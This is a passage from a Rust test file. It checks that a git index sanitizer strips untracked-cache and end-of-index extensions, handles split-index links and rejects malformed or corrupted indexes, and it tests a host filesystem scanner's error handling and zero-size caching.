    let exts: &[(&[u8; 4], &[u8])] = &[(b"TREE", b"\x001 0\n"), (b"UNTR", b"Location /srv/ws\0"), (b"EOIE", &[0; 24]), (b"REUC", b"a\0")];
    for (version, hash_len) in [(2, 20), (3, 20), (4, 20), (2, 32), (4, 32)] {
        let index = dirc(version, hash_len, &["a/b", "a/c", "d"], exts);
        let clean = sanitize(&index, hash_len).unwrap_or_else(|| panic!("v{version} with {hash_len}-byte ids parses"));
        let text = String::from_utf8_lossy(&clean.bytes);
        assert!(text.contains("TREE") && text.contains("REUC") && !text.contains("UNTR") && !text.contains("EOIE"), "v{version}");
        assert_eq!(sanitize(&clean.bytes, hash_len).map(|again| again.bytes), Some(clean.bytes.clone()), "the result is a valid index");
    }
    // A shared index that loses an extension gets a new id: the linking
    // index is pointed at it and sealed again.
    let shared = sanitize(&dirc(2, 20, &["x"], &[(b"UNTR", b"/srv/ws\0")]), 20).unwrap();
    let mut link = vec![0x77; 20];
    link.extend_from_slice(&[0u8; 24]);
    let mut index = sanitize(&dirc(2, 20, &[], &[(b"link", &link)]), 20).unwrap();
    assert_eq!(index.shared(20), Some(&[0x77; 20][..]));
    index.relink(shared.id(20));
    assert_eq!(index.shared(20), Some(shared.id(20)));
    assert_sealed_index(&index.bytes);
    assert!(sanitize(&dirc(2, 20, &[], &[(b"link", &[0u8; 44])]), 20).unwrap().shared(20).is_none(), "a null link names no shared index");
    // An empty name (a split index's replacement entry) parses in v2 to v4
    // with a link, and is refused without one.
    for version in [2, 3, 4] {
        assert!(sanitize(&dirc(version, 20, &["", "a"], &[(b"link", &link)]), 20).is_some(), "v{version}: a replacement entry");
        assert!(sanitize(&dirc(version, 20, &["", "a"], &[]), 20).is_none(), "v{version}: an empty name without a link");
    }
    // A skipped checksum (all zeros) is accepted; anything that does not
    // parse is refused.
    let good = dirc(2, 20, &["a"], &[]);
    let mut skipped = good.clone();
    let body = skipped.len() - 20;
    skipped[body..].fill(0);
    assert!(sanitize(&skipped, 20).is_some(), "skipHash");
    let mut flipped = good.clone();
    flipped[13] ^= 1;
    let body = &good[..good.len() - 20];
    let past_end = [body, b"TREE", &100u32.to_be_bytes()].concat();
    for (what, bad) in [
        ("a wrong checksum", flipped),
        ("a name length that disagrees", with_sum([&body[..73], &[2], &body[74..]].concat())),
        ("an extended entry in v2", with_sum([&body[..72], &[0x40], &body[73..]].concat())),
        ("version 5", with_sum([&body[..7], &[5], &body[8..]].concat())),
        ("a truncated entry", with_sum(body[..30].to_vec())),
        ("an extension past the end", with_sum(past_end)),
        ("an unknown required extension", dirc(2, 20, &["a"], &[(b"abcd", b"")])),
    ] {
        assert!(sanitize(&bad, 20).is_none(), "{what} is refused");
    }
}

/// `body` sealed with its SHA-1, so only its content is wrong.
fn with_sum(mut body: Vec<u8>) -> Vec<u8> {
    let sum = sha1(&body);
    body.extend_from_slice(&sum);
    body
}

#[test]
fn unreadable_or_missing_roots_are_errors_and_zero_cap_caches_nothing() {
    let tmp = TempDir::new();
    assert!(HostBaseFs::scan(&tmp.0.join("missing")).is_err());
    write(&tmp.0.join("file"), b"not a dir");
    assert!(HostBaseFs::scan(&tmp.0.join("file")).is_err());
    // A zero cap still serves reads, from the host every time.
    let ws = tmp.0.join("ws");
    write(&ws.join("f.txt"), b"hello");
    write(&ws.join("bad\nname"), b"left out: not a valid FUSE name");
    let mut base = HostBaseFs::scan_with_cache_cap(&ws, 0).unwrap();
    assert!(!base.tree.entries.keys().any(|p| p.contains('\n')));
    assert_eq!(base.report.skipped, 1);
    let (id, len) = base_id(&base.tree, "f.txt");
    for round in 1..=2 {
        assert_eq!(read_all(&mut base.provider, id, len).unwrap(), b"hello");
        assert_eq!(base.provider.read_calls(), round);
    }
    assert_eq!(base.provider.cached_bytes(), 0);
}
